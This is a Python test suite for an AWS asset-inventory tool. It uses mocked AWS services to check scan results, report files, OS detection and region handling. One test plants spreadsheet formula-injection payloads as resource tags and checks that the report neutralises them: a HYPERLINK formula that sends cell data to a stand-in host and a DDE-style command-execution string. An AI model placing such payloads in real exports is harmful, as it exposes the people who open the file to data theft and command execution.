import json
import os

import boto3
import pytest
from moto import mock_aws
from openpyxl import load_workbook

from cloudcensus.cli import iam_policy, main
from cloudcensus.registry import COLLECTORS, load_all, select
from cloudcensus.runner import run_scan
from cloudcensus.session import AwsContext

REGION = "us-east-1"


@pytest.fixture(autouse=True)
def fake_creds(monkeypatch):
    for k, v in {"AWS_ACCESS_KEY_ID": "testing", "AWS_SECRET_ACCESS_KEY": "testing",
                 "AWS_SESSION_TOKEN": "testing", "AWS_DEFAULT_REGION": REGION}.items():
        monkeypatch.setenv(k, v)
    monkeypatch.delenv("AWS_PROFILE", raising=False)


def seed():
    ec2 = boto3.client("ec2", region_name=REGION)
    vpc = ec2.create_vpc(CidrBlock="10.10.0.0/16")["Vpc"]["VpcId"]
    sg = ec2.create_security_group(GroupName="web", Description="web", VpcId=vpc)["GroupId"]
    ec2.authorize_security_group_ingress(GroupId=sg, IpPermissions=[
        {"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}])
    ami = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    ec2.run_instances(ImageId=ami, MinCount=1, MaxCount=1, InstanceType="t3.micro",
                      TagSpecifications=[{"ResourceType": "instance", "Tags": [{"Key": "Name", "Value": "web1"}]}])
    boto3.client("s3", region_name=REGION).create_bucket(Bucket="cc-test-bucket")
    iam = boto3.client("iam")
    iam.create_user(UserName="alice")
    iam.create_access_key(UserName="alice")
    iam.create_policy(PolicyName="too-broad", PolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}))
    iam.create_role(RoleName="app", AssumeRolePolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Principal": {"Service": "ec2.amazonaws.com"},
                                                 "Action": "sts:AssumeRole"}]}))
    boto3.client("kms", region_name=REGION).create_key(Description="app key")
    boto3.client("rds", region_name=REGION).create_db_instance(
        DBInstanceIdentifier="db1", DBInstanceClass="db.t3.micro", Engine="postgres",
        MasterUsername="u", MasterUserPassword="password123", AllocatedStorage=20)


@mock_aws
def test_full_scan_and_outputs(tmp_path):
    seed()
    aws = AwsContext()
    assert aws.partition == "aws" and not aws.fips
    res = run_scan(aws, select(["all"]), [REGION], workers=4, quiet=True)

    assert {r["Name"] for r in res.rows["ec2_instances"]} == {"web1"}
    open_rules = [r for r in res.rows["security_group_rules"] if r["OpenToWorld"]]
    assert any(r["Ports"] == "22" for r in open_rules)
    assert [b["Bucket"] for b in res.rows["s3_buckets"]] == ["cc-test-bucket"]
    alice = next(u for u in res.rows["iam_users"] if u["UserName"] == "alice")
    assert alice["ActiveAccessKeys"] == 1
    assert any(p["PolicyName"] == "too-broad" and p["GrantsFullAdmin"] for p in res.rows["iam_policies"])
    assert any(r["RoleName"] == "app" and "ec2.amazonaws.com" in r["TrustedPrincipals"]
               for r in res.rows["iam_roles"])
    assert len(res.rows["kms_keys"]) == 1
    assert res.rows["rds_instances"][0]["DBInstanceIdentifier"] == "db1"
    assert all(r["Account"] == aws.account for rows in res.rows.values() for r in rows)

    real_errors = [e for e in res.errors if e["Severity"] == "error"]
    print("errors:", real_errors)

    from cloudcensus.output import write_all
    paths = write_all(res, tmp_path, ["xlsx", "csv", "json"], "TEST")
    wb = load_workbook(paths[0])
    assert "Summary" in wb.sheetnames and "EC2 Instances" in wb.sheetnames
    assert wb["EC2 Instances"].max_row == 2
    assert (paths[1] / "EC2 Instances.csv").exists()
    assert json.loads(paths[2].read_text())["account"] == aws.account


@mock_aws
def test_cli_scan_subset(tmp_path, capsys):
    seed()
    rc = main(["scan", "-r", REGION, "-s", "core,iam_users", "-f", "xlsx", "-o", str(tmp_path), "-q"])
    assert rc == 0
    out = capsys.readouterr().out.strip()
    assert out.endswith(".xlsx") and os.path.exists(out)
    wb = load_workbook(out)
    assert "IAM Users" in wb.sheetnames and "KMS Customer-Managed Keys" not in wb.sheetnames


def test_bad_args():
    assert main(["scan", "-s", "nope", "-q"]) == 2
    assert main(["scan", "-f", "pdf", "-q"]) == 2


def test_registry_and_policy():
    load_all()
    assert len(COLLECTORS) >= 20
    assert all(c.actions for c in COLLECTORS.values())
    pol = iam_policy(["all"])
    acts = pol["Statement"][0]["Action"]
    assert "ec2:DescribeInstances" in acts and not any(a.split(":")[1].startswith(("Put", "Delete", "Create"))
                                                       for a in acts)


@mock_aws
def test_govcloud_partition_and_fips(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-gov-west-1")
    aws = AwsContext()
    # moto reports the partition from the region; FIPS should switch on automatically.
    assert aws.partition == "aws-us-gov"
    assert aws.fips is True
    assert aws.home_region == "us-gov-west-1"
    assert aws.client("ec2", "us-gov-west-1").meta.config.use_fips_endpoint is True
    assert not aws.client("route53", "us-gov-west-1").meta.config.use_fips_endpoint
    # Capture the real request host: S3 should go to the s3-fips endpoint.
    s3 = aws.client("s3", "us-gov-west-1")
    hosts = []
    s3.meta.events.register("before-send", lambda request, **_: hosts.append(request.url))
    s3.list_buckets()
    assert "s3-fips.us-gov-west-1" in hosts[0]
    assert set(aws.enabled_regions()) <= {"us-gov-west-1", "us-gov-east-1"}


@pytest.mark.parametrize("text,ver,expected", [
    ("Microsoft Windows Server 2016 Datacenter", "10.0.14393", "Windows Server 2016"),
    ("Microsoft Windows Server 2022 Datacenter", "10.0.20348", "Windows Server 2022"),
    ("Windows_Server-2012-R2_RTM-English-64Bit-Base-2023.01.11", "", "Windows Server 2012 R2"),
    ("Microsoft Windows", "10.0.17763", "Windows Server 2019"),
    ("Red Hat Enterprise Linux Server", "7.9", "RHEL 7"),
    ("Red Hat Enterprise Linux", "8.6", "RHEL 8"),
    ("RHEL-6.10_HVM-20190128-x86_64-0-Hourly2-GP2", "", "RHEL 6"),
    ("RHEL-9.4.0_HVM-20240605-x86_64-82-Hourly2-GP3", "", "RHEL 9"),
    ("Amazon Linux", "2", "Amazon Linux 2"),
    ("al2023-ami-2023.5.20240624.0-kernel-6.1-x86_64", "", "Amazon Linux 2023"),
    ("ubuntu/images/hvm-ssd/ubuntu-focal-20.04-amd64-server-20240531", "", "Ubuntu 20.04"),
    ("golden-image-app-v3", "", ""),
])
def test_os_normalize(text, ver, expected):
    from cloudcensus.osinfo import normalize
    assert normalize(text, ver)[0] == expected


@mock_aws
def test_ec2_os_detection_from_ami(tmp_path):
    ec2 = boto3.client("ec2", region_name=REGION)
    src = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    inst = ec2.run_instances(ImageId=src, MinCount=1, MaxCount=1)["Instances"][0]["InstanceId"]
    rhel = ec2.create_image(InstanceId=inst, Name="RHEL-7.9_HVM-20230809-x86_64-0-Hourly2-GP2")["ImageId"]
    win = ec2.create_image(InstanceId=inst, Name="Windows_Server-2016-English-Full-Base-2024.01.10")["ImageId"]
    ec2.run_instances(ImageId=rhel, MinCount=2, MaxCount=2)
    ec2.run_instances(ImageId=win, MinCount=1, MaxCount=1)
    res = run_scan(AwsContext(), select(["ec2_instances"]), [REGION], quiet=True)
    by_ami = {r["ImageId"]: r for r in res.rows["ec2_instances"]}
    assert by_ami[rhel]["OS"] == "RHEL 7" and by_ami[rhel]["OSVersion"] == "7.9"
    assert by_ami[rhel]["OSSupport"].startswith("End of maintenance")
    assert by_ami[win]["OS"] == "Windows Server 2016"
    assert by_ami[rhel]["OSSource"].startswith("AMI name")

    from cloudcensus.output import os_summary, write_all
    summ = {s["OS"]: s for s in os_summary(res)}
    assert summ["RHEL 7"]["Total"] == 2 and summ["Windows Server 2016"]["Running"] >= 1
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"])[0])
    assert "OS Summary" in wb.sheetnames


def test_ssm_beats_ami():
    from cloudcensus.osinfo import classify
    row = classify({"PlatformDetails": "Windows"},
                   {"PlatformName": "Microsoft Windows Server 2022 Datacenter", "PlatformVersion": "10.0.20348",
                    "PingStatus": "Online"},
                   {"Name": "Windows_Server-2016-English-Full-Base-2020.01.01"})
    assert row["OS"] == "Windows Server 2022" and row["OSSource"] == "SSM agent" and row["SSMAgent"] == "Online"


@mock_aws
def test_report_title(tmp_path):
    from cloudcensus.output import write_xlsx
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    month = res.started.strftime("%b %Y")
    wb = load_workbook(write_xlsx(res, tmp_path / "a.xlsx", "TestSystem"))
    assert wb["Summary"]["A1"].value == f"<System name> - AWS Asset Inventory - {month}"
    wb = load_workbook(write_xlsx(res, tmp_path / "b.xlsx", ""))
    assert wb["Summary"]["A1"].value == f"AWS Asset Inventory - {month}"


@mock_aws
def test_file_names_and_properties(tmp_path):
    import zipfile
    from cloudcensus.output import write_all
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    month = res.started.strftime("%b %Y")
    p1 = write_all(res, tmp_path, ["xlsx", "csv"], "example_system")
    assert p1[0].name == f"example_system - AWS Asset Inventory - {month}.xlsx"
    assert (p1[1] / "VPCs.csv").exists()
    p2 = write_all(res, tmp_path, ["xlsx"], "example_system")
    assert p2[0].name.endswith(f"{month} (2).xlsx")
    with zipfile.ZipFile(p1[0]) as z:
        blob = (z.read("docProps/core.xml") + z.read("docProps/app.xml")).decode().lower()
    assert "openpyxl" not in blob and "microsoft excel" in blob
    wb = load_workbook(p1[0])
    assert wb.properties.creator == wb.properties.lastModifiedBy == res.arn.split("/")[-1]


@mock_aws
def test_errors_go_to_separate_workbook(tmp_path):
    from cloudcensus.output import write_all
    res = run_scan(AwsContext(), select(["vpcs", "ec2_instances"]), [REGION], quiet=True)
    res.errors.append({"Collector": "vpcs", "Region": REGION, "Severity": "error",
                       "Code": "AccessDenied", "Message": "not authorized to perform ec2:DescribeVpcs"})
    paths = write_all(res, tmp_path, ["xlsx", "csv", "json"], "TestSystem")
    report, csvdir, js, errs = paths
    assert errs.name.endswith(" - Scan Errors.xlsx")
    wb = load_workbook(report)
    assert "Errors" not in wb.sheetnames
    cells = [str(c.value) for row in wb["Summary"].iter_rows() for c in row if c.value is not None]
    assert not any("error" in v.lower() for v in cells)
    assert not any("rror" in f.name for f in csvdir.iterdir())
    assert "errors" not in json.loads(js.read_text())
    ews = load_workbook(errs)["Scan Errors"]
    vals = [c.value for row in ews.iter_rows() for c in row]
    assert "AccessDenied" in vals and "VPCs" in vals
    # No errors -> no errors workbook
    res.errors.clear()
    assert not any("Scan Errors" in p.name for p in write_all(res, tmp_path / "clean", ["xlsx"], "TestSystem"))


@mock_aws
def test_region_shortcuts():
    from cloudcensus.cli import resolve_regions
    aws = AwsContext()
    us = resolve_regions(aws, ["us"])
    assert us and all(r.startswith("us-") for r in us) and "us-east-1" in us and "us-west-2" in us
    assert not any(r.startswith(("eu-", "ap-", "ca-", "sa-")) for r in us)
    assert resolve_regions(aws, ["us", "eu-west-1"])[-1] == "eu-west-1"
    assert len(resolve_regions(aws, ["all"])) > len(us)
    assert resolve_regions(aws, ["us-east-1", "US-EAST-1"]) == ["us-east-1"]
    with pytest.raises(ValueError):
        resolve_regions(aws, ["us-gov-west-1"])  # wrong partition for commercial creds


@mock_aws
def test_region_shortcut_govcloud(monkeypatch):
    from cloudcensus.cli import resolve_regions
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-gov-west-1")
    assert set(resolve_regions(AwsContext(), ["us"])) == {"us-gov-west-1", "us-gov-east-1"}


@mock_aws
def test_menu_us_regions(tmp_path, monkeypatch, capsys):
    # profile, groups=1 (core), no per-type pick, regions choice 1 (US), format 1 (xlsx), outdir, name
    answers = iter(["", "1", "n", "1", "1", str(tmp_path), "TestSystem"])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    import cloudcensus.cli as cli
    seen = {}
    real = cli.run_scan
    monkeypatch.setattr(cli, "run_scan", lambda aws, cols, regions, **kw: seen.setdefault("r", regions) and real(
        aws, cols[:1], regions[:1], **kw))
    assert main([]) == 0
    assert seen["r"] and all(r.startswith("us-") for r in seen["r"])


@mock_aws
def test_formula_injection_neutralised(tmp_path):
    """A tag like =HYPERLINK(...) must never become a live formula in the xlsx or CSV."""
    import zipfile
    from cloudcensus.output import write_all
    evil = '=HYPERLINK("http://evil.example/?d="&A1,"Click me")'
    ec2 = boto3.client("ec2", region_name=REGION)
    for val in (evil, "+cmd|' /C calc'!A0", "@SUM(1+1)", "-2+3"):
        ec2.create_vpc(CidrBlock="10.9.0.0/16",
                       TagSpecifications=[{"ResourceType": "vpc", "Tags": [{"Key": "Name", "Value": val}]}])
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    xlsx, csvdir = write_all(res, tmp_path, ["xlsx", "csv"], "=EVIL()")
    with zipfile.ZipFile(xlsx) as z:
        for name in z.namelist():
            if name.startswith("xl/worksheets/"):
                assert "<f>" not in z.read(name).decode(), name
    names = [c.value for row in load_workbook(xlsx)["VPCs"].iter_rows() for c in row]
    assert evil in names  # still shown, as plain text
    text = (csvdir / "VPCs.csv").read_text()
    assert "'=HYPERLINK" in text and "'+cmd" in text and "'@SUM" in text and "'-2+3" in text
